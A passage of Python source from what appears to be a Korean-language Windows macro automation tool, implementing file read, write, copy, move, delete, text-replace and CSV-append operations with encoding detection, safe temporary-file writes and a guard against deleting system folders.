        tried = "·".join(cls.FILE_ENCODING_NAMES.get(c, c) for c in candidates)
        raise ValueError(
            f"파일 텍스트를 {tried}(으)로 읽을 수 없습니다: {path} — 액션의 '파일 인코딩'을 다른 것으로 변경해 보세요"
            f"(글 파일이 아니면 읽을 수 없습니다).")

    @staticmethod
    def _text_file_encoding(path):
        """이미 있는 글 파일의 (맨 앞 표식, 글자 코드) - 글자를 덧붙이거나 바꿀 때 그 파일의 것을 따른다."""
        import codecs
        with open(path, "rb") as handle:
            head = handle.read(3)
            for mark, name in ((codecs.BOM_UTF8, "utf-8"), (codecs.BOM_UTF16_LE, "utf-16-le"),
                               (codecs.BOM_UTF16_BE, "utf-16-be")):
                if head.startswith(mark):
                    return mark, name
            handle.seek(0)
            decoder = codecs.getincrementaldecoder("utf-8")()
            try:
                while True:
                    chunk = handle.read(1024 * 1024)
                    decoder.decode(chunk, final=not chunk)
                    if not chunk:
                        return b"", "utf-8"
            except UnicodeDecodeError:
                # 한두 곳만 깨진 UTF-8 파일(로그가 끊긴 자리 등)은 UTF-8로 본다 - 옛 코드표의 한글은 거의 다 깨져 읽힌다.
                handle.seek(0)
                text = handle.read(MacroEngine.FILE_MAX_READ).decode("utf-8", errors="replace")
                good = len(re.findall(r"[^\x00-\x7f\ufffd]", text))
                return b"", "utf-8" if good > text.count("\ufffd") else window_utils.legacy_encoding()

    @classmethod
    def _encode_for_file(cls, text, encoding, existing=False, errors="strict"):
        """파일에 쓸 글을 바이트로. **파일을 열기 전에** 부른다 - 못 담는 글자가 있으면 파일은 그대로 두고 무엇을 할지 알린다."""
        try:
            return text.encode(encoding, errors)
        except UnicodeEncodeError as exc:
            letter = text[exc.start]
            shown = f"U+{ord(letter):04X}" if "\ud800" <= letter <= "\udfff" else letter
            name = cls.FILE_ENCODING_NAMES.get(encoding, encoding)
            if existing:
                raise ValueError(
                    f"'{shown}' 문자는 {name} 파일에 저장할 수 없어 파일을 변경하지 않았습니다. 파일을 메모장에서 열고 "
                    f"'다른 이름으로 저장'의 인코딩을 UTF-8로 선택해 저장한 뒤 다시 실행하세요.") from exc
            raise ValueError(
                f"'{shown}' 문자는 {name} 파일에 저장할 수 없어 파일을 변경하지 않았습니다. "
                f"액션의 '파일 인코딩'에서 '자동' 또는 'UTF-16'을 선택하세요.") from exc

    @staticmethod
    def _spare_name(path):
        """같은 폴더에서 아직 쓰지 않는 짧은 이름(긴 이름에 덧붙이면 길이 한도를 넘는다)."""
        import uuid
        while True:
            name = os.path.join(os.path.dirname(path), f"~rn{uuid.uuid4().hex[:6]}{os.path.splitext(path)[1][:6].rstrip('. ')}")
            if not os.path.lexists(name):
                return name

    @classmethod
    def _temp_beside(cls, path):
        """같은 폴더에 만든 빈 임시 파일. 만들 수 없는 폴더나 너무 긴 경로면 None(그때는 예전처럼 바로 쓴다)."""
        import errno
        temporary = cls._spare_name(path)
        try:
            with open(temporary, "wb"):
                return temporary
        except OSError as exc:
            if exc.errno == errno.ENOSPC:
                raise                   # 디스크가 가득 찼다 - 바로 쓰면 원래 파일이 비워진다
            return None

    @classmethod
    def _put_in_place(cls, temporary, path):
        """다 쓴 임시 파일의 내용을 제자리에 넣는다. 있던 파일은 **내용만** 바꾼다 - 파일을 바꿔치기하면 따로 준 권한과
        하드 링크가 사라지고, 다른 프로그램이 읽고 있는 파일에는 쓸 수 없었다. 잠긴 파일은 여기서 열리지 않아 그대로 남는다."""
        import shutil
        if not os.path.exists(path):
            try:
                with open(temporary, "r+b") as written:     # 다른 드라이브로 옮길 때는 이 뒤에 원본을 지운다 - 디스크에 쓴 것부터 확실히
                    os.fsync(written.fileno())
            except PermissionError:
                pass                                        # 읽기 전용 원본의 사본
            os.replace(temporary, path)
            return
        with open(temporary, "rb") as source, open(path, "r+b") as target:
            before, after = os.path.getsize(path), os.path.getsize(temporary)
            if after > before:
                try:
                    target.truncate(after)          # 늘어날 자리부터 잡는다 - 디스크가 모자라면 아직 아무것도 바꾸지 않았다
                except OSError:
                    target.truncate(before)
                    raise
            shutil.copyfileobj(source, target, 1024 * 1024)
            target.truncate()
            target.flush()
            os.fsync(target.fileno())
        cls._discard(temporary)

    @classmethod
    def _write_file(cls, path, data):
        """파일 내용을 통째로 바꾼다. 쓸 내용을 다 만들지 못하면 원래 파일은 그대로다."""
        temporary = cls._temp_beside(path)
        try:
            with open(temporary or path, "wb") as handle:
                handle.write(data)
                handle.flush()
                os.fsync(handle.fileno())
            if temporary:
                cls._put_in_place(temporary, path)
        finally:
            cls._discard(temporary)

    @classmethod
    def _copy_file(cls, source, destination):
        """파일 하나를 복사한다. 원본을 다 읽지 못하면 목적지에 있던 파일은 그대로다."""
        import shutil
        temporary = None if os.path.isdir(destination) else cls._temp_beside(destination)
        try:
            shutil.copy2(source, temporary or destination)
            if temporary:
                cls._put_in_place(temporary, destination)
                shutil.copystat(source, destination)
        finally:
            cls._discard(temporary)

    @staticmethod
    def _discard(path, ours=True):
        """지운다(없으면 그만). `ours`면 우리가 만든 사본이나 옮기고 남은 원본이라 읽기 전용이어도 지운다."""
        import shutil
        import stat
        if not path or not os.path.lexists(path):
            return

        def writable(remove, item, exc):
            if remove not in (os.unlink, os.remove, os.rmdir) or not (ours or os.path.isdir(item)):
                raise exc
            os.chmod(item, stat.S_IWRITE)
            remove(item)
        if os.path.isdir(path) and not os.path.islink(path) and not os.path.isjunction(path):
            shutil.rmtree(path, onexc=writable)
        else:
            try:
                os.unlink(path)             # 연결 폴더·링크는 연결만 지운다(가리키는 폴더는 그대로)
            except PermissionError as exc:
                writable(os.unlink, path, exc)

    def _discard_or_tell(self, leftover, label, ours=True):
        """일은 끝났고 예전 것만 남았다. 못 지우면 어디에 남았는지 알린다."""
        problem = None
        try:
            self._discard(leftover, ours)
        except OSError as exc:
            problem = exc
        if problem or os.path.lexists(leftover):
            self._warn_step(f"'{label}': 작업은 끝났지만 이전 파일을 삭제하지 못해 '{leftover}'에 남아 있습니다",
                            problem or OSError(leftover), once_key=f"file_leftover:{leftover}")

    def _move(self, path, destination, label):
        """옮긴다. 목적지에 있던 것은 **옮기기에 성공한 뒤에** 지운다 - 예전엔 먼저 지우고 옮겨서, 원본이 열려 있으면
        목적지 파일만 사라졌다(2027-01-02)."""
        aside = None
        if os.path.exists(destination):
            if os.path.isdir(destination) and not os.path.isjunction(destination):
                for root, _folders, files in os.walk(destination):
                    for name in files:
                        if not os.access(os.path.join(root, name), os.W_OK):
                            raise OSError(f"덮어쓸 폴더에 읽기 전용 파일이 있어 이동하지 않았습니다: {os.path.join(root, name)}")
            elif os.path.isfile(destination) and not os.access(destination, os.W_OK):
                raise PermissionError(destination)          # 읽기 전용 파일은 예전처럼 덮어쓰지 않는다
            aside = self._spare_name(destination)
            try:
                os.rename(destination, aside)
            except OSError:
                if not os.path.isdir(destination):
                    raise
                aside = None
        try:
            left = (self._replace_open_folder if os.path.lexists(destination) else self._move_to_free_place)(
                path, destination, label)
        except BaseException as exc:
            if aside:
                try:
                    os.rename(aside, destination)
                except OSError:
                    raise OSError(f"이동에 실패했고, 목적지에 있던 파일의 이름도 되돌리지 못했습니다. "
                                  f"그 파일은 '{aside}'에 있습니다. ({exc})") from exc
            raise
        if aside:
            self._discard_or_tell(aside, label, ours=False)
        if left:
            raise OSError(f"복사는 끝났지만 원본을 모두 삭제하지 못했습니다(다른 프로그램이 열고 있을 수 있습니다). 남아 있는 원본: {left}")

    def _replace_open_folder(self, path, destination, label):
        """탐색기가 하위 폴더를 보고 있어 이름을 바꿀 수 없는 폴더를 대체한다. 새 것을 옆에 다 옮겨 둔 **뒤에** 예전 것을 지운다."""
        for root, _folders, files in os.walk(destination):
            for name in files:
                item = os.path.join(root, name)
                os.rename(item, item)               # 다른 프로그램이 열고 있어 지울 수 없는 파일이면 여기서 끝난다 - 아직 그대로다
        ready = self._spare_name(destination)
        left = self._move_to_free_place(path, ready, label)
        try:
            self._discard(destination, ours=False)
            os.rename(ready, destination)
        except OSError:
            if not left and not os.path.lexists(path):
                self._move_to_free_place(ready, path, label)
            raise
        return left

    def _move_to_free_place(self, path, destination, label):
        """빈 자리로 옮긴다 → 지우지 못하고 남은 원본의 경로(없으면 None)."""
        import errno
        import shutil
        folder = os.path.isdir(path)
        try:
            os.rename(path, destination)
            return None
        except OSError as exc:
            # 파일은 같은 드라이브에서 안 되면 옮길 수 없는 것이다(열려 있음·권한 없음). 폴더는 탐색기가 하위 폴더를 보고 있기만
            # 해도 이름이 바뀌지 않으므로, 예전처럼 복사한 뒤 원본을 지운다.
            if (not folder and exc.errno != errno.EXDEV) or os.path.lexists(destination):
                raise
        leftover = None
        try:
            if folder:
                shutil.copytree(path, destination, symlinks=True)
            else:
                # 원본이 잠겨 있는지는 지우기 전에 이름을 바꿔 보아 안다.
                self._copy_file(path, destination)
                leftover = self._spare_name(path)
                os.rename(path, leftover)
        except BaseException:
            self._discard(destination)              # 원본이 그대로 있으니 사본은 남기지 않는다
            raise
        if not folder:
            self._discard_or_tell(leftover, label)
            return None
        try:
            self._discard(path)
        except OSError:
            pass
        return next((os.path.join(root, name) for root, _folders, files in os.walk(path) for name in files),
                    path if os.path.lexists(path) else None)

    @staticmethod
    def _is_protected_path(path):
        """지우면 PC가 망가지는 자리인가.

        완벽한 목록이 아니다(그런 것은 없다). 실수로 `C:\\`나 `${폴더}`가 빈 값이 되어
        시스템 폴더를 가리키게 되는 경우를 잡는 것이 목적이다 - 그 실수는 흔하고
        결과는 되돌릴 수 없다."""
        import os
        raw = str(path or "").strip()
        # **빈 경로를 먼저 막는다.** normpath("")는 "."이 되고 abspath(".")는 지금
        # 작업 폴더가 되어버린다 - `${폴더}`가 빈 값이 되는 흔한 실수가 곧 "Ornel이
        # 있는 폴더를 지운다"가 된다. 여기가 그 경로를 끊는 자리다.
        if not raw or raw in (".", ".."):
            return True
        try:
            resolved = os.path.abspath(os.path.normpath(raw))
        except Exception:
            return True
        if not resolved:
            return True
        drive, tail = os.path.splitdrive(resolved)
        if tail in ("", os.sep, "/"):
            return True   # 드라이브 뿌리 (C:\)
        lowered = resolved.casefold().rstrip("\\/")
        for env in ("SystemRoot", "windir", "ProgramFiles", "ProgramFiles(x86)",
                    "ProgramData"):
            guarded = os.environ.get(env)
            if not guarded:
                continue
            guarded = os.path.abspath(guarded).casefold().rstrip("\\/")
            if lowered == guarded or lowered.startswith(guarded + os.sep):
                return True
        return False

    @staticmethod
    def _send_to_recycle_bin(path):
        """휴지통으로 보낸다(SHFileOperationW). 새 의존성 없이 ctypes만 쓴다.

        파일도 폴더도 같은 함수로 처리된다. 경로는 **이중 널로 끝나야** 한다 -
        이 API가 여러 경로를 널로 이어붙인 목록으로 받기 때문이다."""
        import os

        class _SHFILEOPSTRUCTW(ctypes.Structure):
            _fields_ = [
                ("hwnd", wintypes.HWND),
                ("wFunc", wintypes.UINT),
                ("pFrom", wintypes.LPCWSTR),
                ("pTo", wintypes.LPCWSTR),
                ("fFlags", ctypes.c_uint16),
                ("fAnyOperationsAborted", wintypes.BOOL),
                ("hNameMappings", ctypes.c_void_p),
                ("lpszProgressTitle", wintypes.LPCWSTR),
            ]

        FO_DELETE = 0x0003
        FOF_ALLOWUNDO = 0x0040          # 이게 곧 "휴지통으로"
        FOF_NOCONFIRMATION = 0x0010     # 매크로 도중에 확인 창이 뜨면 매달린다
        FOF_SILENT = 0x0004
        FOF_NOERRORUI = 0x0400

        op = _SHFILEOPSTRUCTW()
        op.wFunc = FO_DELETE
        op.pFrom = os.path.abspath(path) + "\0\0"
        op.fFlags = FOF_ALLOWUNDO | FOF_NOCONFIRMATION | FOF_SILENT | FOF_NOERRORUI
        result = ctypes.windll.shell32.SHFileOperationW(ctypes.byref(op))
        if result != 0:
            raise OSError(f"휴지통으로 이동하지 못했습니다 (코드 {result})")
        if op.fAnyOperationsAborted:
            raise OSError("삭제가 중간에 취소되었습니다.")

    def _file_operation(self, action):
        import os
        import shutil

        label = action.get("name") or "파일·폴더 작업"
        op = action.get("op") or "exists"
        if op not in self.FILE_OPS:
            self._step_failed(action, f"'{label}': 알 수 없는 파일 작업입니다: {op}",
                                 ValueError(op), once_key=f"file_op:{op}")
            return

        try:
            path = self._expand_placeholders(action.get("path") or "", label=label).strip()
            dest = self._expand_placeholders(action.get("dest") or "", label=label).strip()
        except Exception as exc:
            self._step_failed(action, self._unfilled_message(label, exc), exc,
                                 once_key=f"file_secret:{label}")
            return
        if not path:
            self._step_failed(action, f"'{label}': 대상 경로가 비어 있습니다",
                                 ValueError("path"), once_key=f"file_nopath:{label}")
            return
        path = self.resolve_user_path(path)
        dest = self.resolve_user_path(dest) if dest else dest

        try:
            # 전체 경로가 아니면 하지 않는다 - 예전엔 '바탕화면\보고서'가 Ornel이 켜진 폴더 기준으로 풀려 엉뚱한 곳의
            # 파일을 찾고 옮겼다(2026-11-09 처음 쓰는 사람 시험 3차). 실패 처리(계속/정지/묻기)는 다른 실패와 같다.
            for p, what in ((path, "대상"), (dest, "목적지")):
                if p and not os.path.isabs(p):
                    raise ValueError(f"{what} 경로 '{p}'는 전체 경로가 아닙니다 - "
                                     f"'바탕화면\\보고서'나 'C:\\작업\\보고서.xlsx'처럼 입력하세요")
            value = self._apply_file_op(op, path, dest, action, label)
            if op == "exists" and action.get("must_exist") and not self._file_appears(path):
                raise FileNotFoundError(f"결과 파일이 없습니다: {path}")
        except Exception as exc:
            if isinstance(exc, PermissionError):
                exc = PermissionError("다른 프로그램(엑셀 등)이 이 파일을 열고 있거나 사용할 권한이 없습니다")
            self._log_and_notify(f"'{label}': 파일 작업에 실패했습니다({op})", exc,
                                 once_key=f"file_fail:{label}")
            on_error = self._on_error_choice(action, f"파일 {op} 작업에 실패했습니다. {exc}")
            # 읽기·목록이 실패한 채 계속 가면 결과 변수를 **비운다**(웹 글자 읽기와 같다). 기본이 '계속'이라, 명단 파일이
            # 없는 날에도 변수에 어제 명단이 남아 '목록의 항목마다'가 어제 사람들에게 또 적었다(2026-11-23 19차 뒤 자리 조사).
            # 텍스트 가공의 '못 찾음'(재료는 있음 - 사용자가 그대로/비우기를 고른다)과 달리 여기는 내용이 정말 없다.
            # 있음·크기는 그대로 둔다(비우면 0처럼 읽혀 '없음'·'0바이트' 갈래로 갈 수 있다). 비웠다는 것은 실패 기록에 적는다.
            var_name = str(action.get("var_name") or "").strip()
            cleared = bool(var_name) and op in ("read", "list") and on_error != "stop"
            self._record_failure(
                "file_op_failed", f"'{label}': {op} 작업에 실패했습니다."
                + (f" 변수 '{var_name}'은(는) 비웠습니다(지난 값으로 잘못 가지 않게)." if cleared else ""),
                detail=f"{exc}\n대상: {path}" + (f"\n목적지: {dest}" if dest else ""),
                outcome=self.ON_ERROR_OUTCOME[on_error],
                action=action)
            self._after_on_error(on_error)
            if cleared and self.is_running:
                self.variables[var_name] = ""
                self._mark_variable_changed(var_name)
            return

        var_name = str(action.get("var_name") or "").strip()
        if var_name and value is None:
            # **담을 값이 없는 작업이다**(폴더 만들기·복사·이동·삭제·쓰기 등). 예전에는
            # 조용히 지나가서 변수가 옛 값 그대로 남았다. 사용자는 결과가 담긴 줄 알고
            # 그 변수로 조건을 걸어 두는데, 그 조건은 영영 안 바뀐다.
            #
            # 값을 돌려주는 작업은 있음·크기·읽기·목록 넷뿐이다.
            self._warn_step(
                f"'{label}'의 '{self.FILE_OP_LABELS.get(op, op)}' 작업은 저장할 결과가"
                f" 없어 변수 '{var_name}'은 그대로 둡니다 (결과가 나오는 작업: "
                + ", ".join(self.FILE_OP_LABELS.get(o, o)
                            for o in self.FILE_OPS_RETURN_VALUE) + ")",
                ValueError(op), once_key=f"file_novalue_var:{label}:{op}")
        elif var_name:
            self.variables[var_name] = value
            self._mark_variable_changed(var_name)
        if self.update_status:
            shown = "" if value is None else self.format_variable_value(value)
            shown = shown_text(shown)
            tail = f" → \"{shown}\"" if var_name and value is not None else ""
            self.update_status(f"📁 '{label}' 완료 ({op}): {os.path.basename(path) or path}{tail}")
        return

    # 사람이 흔히 적는 폴더 이름 → Windows 알려진 폴더(원드라이브로 옮겨진 바탕화면도 따라간다)
    _KNOWN_FOLDER_IDS = {
        "바탕화면": "{B4BFCC3A-DB2C-424C-B029-7FE99A87C641}", "desktop": "{B4BFCC3A-DB2C-424C-B029-7FE99A87C641}",
        "문서": "{FDD39AD0-238F-46AF-ADB4-6C85480369C7}", "documents": "{FDD39AD0-238F-46AF-ADB4-6C85480369C7}",
        "다운로드": "{374DE290-123F-4565-9164-39C4925E467B}", "downloads": "{374DE290-123F-4565-9164-39C4925E467B}",
    }
    _KNOWN_FOLDER_FALLBACK = {"바탕화면": "Desktop", "desktop": "Desktop", "문서": "Documents",
                              "documents": "Documents", "다운로드": "Downloads", "downloads": "Downloads"}

    @classmethod
    def _known_folder(cls, word):
        key = word.lower()
        guid = cls._KNOWN_FOLDER_IDS.get(key)
        if not guid:
            return None
        try:
            import ctypes
            import uuid as _uuid
            from ctypes import wintypes

            class _GUID(ctypes.Structure):
                _fields_ = [("Data1", wintypes.DWORD), ("Data2", wintypes.WORD),
                            ("Data3", wintypes.WORD), ("Data4", ctypes.c_ubyte * 8)]
            u = _uuid.UUID(guid)
            g = _GUID(u.time_low, u.time_mid, u.time_hi_version,
                      (ctypes.c_ubyte * 8)(*u.bytes[8:]))
            out = ctypes.c_wchar_p()
            if ctypes.windll.shell32.SHGetKnownFolderPath(ctypes.byref(g), 0, None, ctypes.byref(out)) == 0:
                path = out.value
                ctypes.windll.ole32.CoTaskMemFree(out)
                if path:
                    return path
        except Exception:
            pass
        return os.path.join(os.path.expanduser("~"), cls._KNOWN_FOLDER_FALLBACK[key])

    @classmethod
    def resolve_user_path(cls, raw):
        """파일 작업 경로를 사람이 적은 뜻대로 푼다: %USERPROFILE% 같은 환경 변수, ~, 그리고 맨 앞의
        '바탕화면 / 문서 / 다운로드'(영어 이름도). 그 밖에는 적은 그대로 - 전체 경로인지는 부르는 쪽이 본다."""
        if not raw:
            return raw
        p = os.path.expanduser(os.path.expandvars(str(raw).strip()))
        head, sep, rest = p.replace("/", "\\").partition("\\")
        base = cls._known_folder(head) if head and not os.path.isabs(p) else None
        if base:
            return os.path.join(base, rest) if rest else base
        return p

    def _apply_file_op(self, op, path, dest, action, label):
        """작업 하나를 실제로 한다. 변수에 담을 값이 있으면 돌려주고, 없으면 None."""
        import os
        import shutil

        overwrite = bool(action.get("overwrite"))

        if op == "exists":
            # 1/0 숫자로 담는다 - "있으면"을 조건으로 바로 걸 수 있어야 한다.
            return 1.0 if os.path.exists(path) else 0.0

        if op == "size":
            if os.path.isdir(path):
                # **"없다"와 "폴더다"는 사용자가 할 일이 다르다.** 없으면 경로를 찾아
                # 나서고, 폴더면 파일 하나를 골라야 한다. 예전에는 둘 다 "파일이
                # 없습니다"였는데, 눈앞에 멀쩡히 있는 폴더를 두고 그 말을 들으면
                # 경로부터 의심하게 된다.
                raise IsADirectoryError(f"폴더는 크기를 잴 수 없습니다 - 파일을 지정하세요: {path}")
            if not os.path.isfile(path):
                raise FileNotFoundError(f"파일이 없습니다: {path}")
            return float(os.path.getsize(path))

        if op == "mkdir":
            os.makedirs(path, exist_ok=True)
            return None

        if op in ("copy", "move"):
            if not dest:
                raise ValueError("복사·이동에는 목적지 경로가 필요합니다.")
            if not os.path.exists(path):
                raise FileNotFoundError(f"원본이 없습니다: {path}")
            # 목적지가 폴더면 그 안으로 넣는다(탐색기에서 끌어다 놓는 것과 같은 뜻). 아직 없는 폴더는 아래에서 만든다.
            into = (os.path.isdir(dest) if os.path.exists(dest)
                    else dest.endswith(("\\", "/")) or os.path.isfile(path) and window_utils.names_a_folder(path, dest))
            if os.path.isdir(path) and self._same_file(path, dest):
                into = False                # 폴더 이름의 대소문자만 바꾸는 것 - 자기 안으로 넣는 것이 아니다
            destination = os.path.join(dest, os.path.basename(path)) if into else dest
            if self._same_file(path, destination):
                names = [os.path.basename(os.path.abspath(p)) for p in (path, destination)]
                if op == "move" and names[0] != names[1] and names[0].casefold() == names[1].casefold():
                    os.rename(path, destination)        # 대소문자만 다른 새 이름(report.TXT → report.txt)
                    return None
                # **원본과 목적지가 같은 파일이다.** 이미 원하는 상태이므로 할 일이 없다
                # (이미 없는 것을 지우는 것이 실패가 아닌 것과 같다).
                #
                # 여기서 그냥 진행하면 아래 덮어쓰기 갈래가 **원본을 지운 뒤** 그것을
                # 옮기려다 실패해서 **파일이 사라진다**(실측). 이름을 바꾸는 액션에서
                # 새 이름이 옛 이름과 같아지는 것은 흔한 일이라(예: 화면에서 읽은 이름이
                # 그대로일 때) 반드시 여기서 끊어야 한다.
                if self.update_status:
                    self.update_status(
                        f"📁 '{label}': 원본과 목적지가 같은 파일입니다 — 건너뜁니다.")
                return None
            if os.path.exists(destination) and not overwrite:
                # 조용히 덮어쓰면 원래 있던 파일이 사라지고 되돌릴 방법이 없다.
                raise FileExistsError(
                    f"목적지에 같은 이름이 이미 있습니다: {destination}"
                    " (덮어쓰려면 '덮어쓰기'를 켜세요)")
            if os.path.isdir(path):
                # Check before mkdir/removal: an ancestor replacement deletes the
                # source too, and a descendant copy can consume its own output.
                source_real = os.path.normcase(os.path.realpath(path))
                destination_real = os.path.normcase(os.path.realpath(destination))
                try:
                    common = os.path.commonpath((source_real, destination_real))
                except ValueError:  # Different drives cannot contain one another.
                    common = None
                if common in (source_real, destination_real):
                    raise ValueError("원본과 목적지 폴더가 서로 포함되는 복사·이동은 할 수 없습니다.")
            parent = os.path.dirname(destination)
            if parent:
                os.makedirs(parent, exist_ok=True)
            if op == "copy":
                if os.path.isdir(path):
                    shutil.copytree(path, destination, dirs_exist_ok=overwrite,
                                    copy_function=self._copy_file if overwrite else shutil.copy2)
                else:
                    self._copy_file(path, destination)
            else:
                # 덮어쓰기를 켠 사용자가 기대하는 것은 "대체"다.
                self._move(path, destination, label)
            return None

        if op == "delete":
            if not os.path.exists(path):
                # 이미 없는 것은 실패가 아니다(창 닫기와 같은 원칙).
                if self.update_status:
                    self.update_status(f"📁 '{label}': 삭제할 것이 이미 없습니다 — 건너뜁니다.")
                return None
            if self._is_protected_path(path):
                raise PermissionError(
                    f"시스템 폴더나 드라이브 전체는 삭제할 수 없습니다: {path}")
            if action.get("permanent"):
                if os.path.isdir(path):
                    shutil.rmtree(path)
                else:
                    os.remove(path)
            else:
                self._send_to_recycle_bin(path)
            return None

        if op in ("read",):
            if os.path.isdir(path):
                # size와 같은 사정이다. 폴더 안의 이름들을 원한 것이라면 '목록' 작업이 있다.
                raise IsADirectoryError(
                    f"폴더는 읽을 수 없습니다 - 파일을 지정하거나 '목록' 작업을 사용하세요: {path}")
            if not os.path.isfile(path):
                raise FileNotFoundError(f"파일이 없습니다: {path}")
            text = self._read_text_file(path, action.get("encoding"), self.FILE_MAX_READ)
            if len(text) > self.FILE_MAX_READ:
                raise ValueError(
                    f"파일이 너무 큽니다(한도 {self.FILE_MAX_READ // (1024 * 1024)}MB).")
            return text

        if op in ("write", "append"):
            content = self._expand_placeholders(action.get("content") or "", label=label)
            if op == "write" and os.path.exists(path) and not overwrite:
                raise FileExistsError(
                    f"이미 있는 파일입니다: {path} (덮어쓰려면 '덮어쓰기'를 켜세요)")
            parent = os.path.dirname(path)
            if parent:
                os.makedirs(parent, exist_ok=True)
            encoding = action.get("encoding") or self.FILE_ENCODING_AUTO
            if op == "write":
                self._write_file(path, self._encode_for_file(content, encoding))
                return None
            if os.path.isfile(path) and os.path.getsize(path):
                # 있는 파일에는 맨 앞 표식(BOM)을 다시 넣지 않는다. '자동'이면 그 파일의 글자 코드를 따른다 - 예전엔
                # CP949·UTF-16 파일 끝에 UTF-8이 붙어, 그 뒤로는 그 파일을 읽을 수 없었다(2027-01-02).
                if encoding == self.FILE_ENCODING_AUTO:
                    encoding = self._text_file_encoding(path)[1]
                elif encoding == "utf-16":
                    encoding = "utf-16-le"
                data = self._encode_for_file(content, encoding, existing=True)
            else:
                data = self._encode_for_file(content, encoding)
            with open(path, "ab") as handle:
                handle.write(data)
            return None

        if op == "append_row":
            self._append_csv_row(path, action, label)
            return None

        if op == "replace":
            self._replace_in_file(path, action, label)
            return None

        if op == "list":
            if not os.path.isdir(path):
                raise NotADirectoryError(f"폴더가 없습니다: {path}")
            return "\n".join(self._list_folder(path, action))

        raise ValueError(f"알 수 없는 파일 작업입니다: {op}")

    def _replace_in_file(self, path, action, label):
        """파일 안의 글자를 찾아 바꾼다. 글자 코드와 줄바꿈 방식은 그 파일의 것을 그대로 둔다.

        찾을 글자가 여러 곳이면 **바꾸지 않고 실패한다**(모두 바꾸기를 켰을 때만 전부) - 엉뚱한 곳을 고치고 성공으로
        끝나는 것이 더 나쁘다. 이미 바뀌어 있으면(찾을 글자는 없고 새 글자가 있으면) 할 일이 없는 것이다."""
        find = self._expand_placeholders(action.get("find") or "", label=label)
        new = self._expand_placeholders(action.get("content") or "", label=label)
        if not find:
            raise ValueError("찾을 텍스트가 비어 있습니다.")
        if not os.path.isfile(path):
            raise FileNotFoundError(f"파일이 없습니다: {path}")
        if os.path.getsize(path) > self.FILE_MAX_READ:
            raise ValueError(f"파일이 너무 큽니다(한도 {self.FILE_MAX_READ // (1024 * 1024)}MB).")
        mark, encoding = self._text_file_encoding(path)
        errors = "strict" if encoding.startswith("utf-16") else "surrogateescape"      # 깨진 글자는 그대로 되돌려 쓴다
        with open(path, "rb") as handle:
            text = handle.read()[len(mark):].decode(encoding, errors)

        def crlf(value):
            return value.replace("\r\n", "\n").replace("\n", "\r\n")

        # 그 파일이 쓰는 줄바꿈으로 먼저 찾는다 - 한 줄을 여러 줄로 바꿀 때 새 줄만 다른 줄바꿈이 되지 않게.
        # 섞여 있는 파일은 적힌 그대로가 먼저다.
        breaks, windows = text.count("\n"), text.count("\r\n")
        pairs = [(find, new), (crlf(find), crlf(new))]
        if breaks and windows == breaks:
            pairs.reverse()
        elif breaks and not windows:
            pairs.insert(0, tuple(value.replace("\r\n", "\n") for value in (find, new)))
        for old, fresh in pairs:
            count = text.count(old)
            if count:
                break
        else:
            # '}'처럼 짧은 글자는 우연히 있을 수 있다 - 넉넉히 길 때만 이미 바뀐 것으로 본다(20자는 추측으로 정한 값).
            if len(new.strip()) >= 20 and (new in text or crlf(new) in text):
                if self.update_status:
                    self.update_status(f"📁 '{label}': 이미 변경돼 있습니다 — 건너뜁니다.")
                return
            raise ValueError("찾을 텍스트가 파일에 없습니다 - 파일 내용이 달라졌을 수 있습니다.")
        if count > 1 and not action.get("replace_all"):
            raise ValueError(f"찾을 텍스트가 {count}곳에 있습니다 - 앞뒤 텍스트를 더 추가해 한 곳으로 좁히거나 '모두 변경'을 켜세요.")
        self._write_file(path, mark + self._encode_for_file(
            text.replace(old, fresh), encoding, existing=True, errors=errors))

    def _append_csv_row(self, path, action, label):
        """📊 표 파일(CSV)에 한 줄 더한다(4차 점검 D3). '이어 쓰기'로 표를 쌓으면 끝에 Enter를 안 쳐 한 줄에 붙고,
        "12,900원"이 두 칸으로 쪼개졌다. 칸은 '한 줄에 한 칸'으로 적고 `${변수}`를 쓴다 - 쉼표·따옴표·줄바꿈은 CSV 규칙대로 감싼다.
        파일이 없으면 머리글(있으면)부터, 있으면 그 파일의 글자 코드를 따르고 끝에 줄바꿈이 없으면 먼저 넣는다."""
        import csv
        import io as _io
        import os
        cells = [self._expand_placeholders(cell, label=label)
                 for cell in str(action.get("content") or "").splitlines()]
        if not cells:
            raise ValueError("추가할 열이 없습니다 - '칸'에 한 줄에 한 열씩 입력하세요.")
        header = [h for h in str(action.get("csv_header") or "").splitlines()]
        exists = os.path.isfile(path) and os.path.getsize(path) > 0
        encoding, lead = "utf-8-sig", ""
        if exists:
            encoding = self._text_file_encoding(path)[1]
            newline = "\n".encode(encoding)
            with open(path, "rb") as handle:
                handle.seek(-min(len(newline), os.path.getsize(path)), os.SEEK_END)
                if handle.read() != newline:
                    lead = "\r\n"
        buffer = _io.StringIO()
        writer = csv.writer(buffer, lineterminator="\r\n")
        if not exists and any(h.strip() for h in header):
            writer.writerow(header)
        writer.writerow(cells)
        data = self._encode_for_file(lead + buffer.getvalue(), encoding, existing=exists)
        parent = os.path.dirname(path)
        if parent:
            os.makedirs(parent, exist_ok=True)
        with open(path, "ab") as handle:
            handle.write(data)

    @staticmethod
    def _same_file(left, right):
        """둘이 같은 파일을 가리키는가.

        경로 글자만 비교하면 안 된다 - Windows는 대소문자를 안 가리고, `a\\..\\a.txt`나
        8.3 짧은 이름처럼 같은 파일을 가리키는 다른 표기가 여럿이다. 실제 파일이 둘 다
        있으면 os.path.samefile이 그걸 정확히 판정한다."""
        import os
        try:
            if os.path.exists(left) and os.path.exists(right):
                return os.path.samefile(left, right)
        except OSError:
            pass
        return (os.path.normcase(os.path.abspath(left))
                == os.path.normcase(os.path.abspath(right)))

    def _warn_if_newest_is_old(self, best, action):
        """📂 '가장 최근 파일'이 **이번 실행을 시작하기 전**에 생긴 파일이면 알린다(멈추지는 않는다). 보고서가 없는 날이나 받기가
        늦은 날, 지난주 파일이 이번 주 파일처럼 옮겨지고 실행은 '끝까지 돎'으로 남았다(실사용 검토 2026-12-01). 오래된 파일을
        일부러 고르는 매크로도 있어 실패로 만들지 않고 실행 결과의 '주의'로 센다. 받은 파일은 📥 파일 받기 기다리기가 맞다."""
        started = getattr(self, "_run_started_wall", None)
        mtime, full = best
        if not isinstance(started, (int, float)) or mtime >= started - 1:
            return
        label = action.get("name") or "폴더 목록"
        when = time.strftime("%m-%d %H:%M", time.localtime(mtime))
        why = (f"📂 '{label}': 가장 최근 파일 '{os.path.basename(full)}'은 이번 실행 전({when})에 생긴 파일입니다 - "
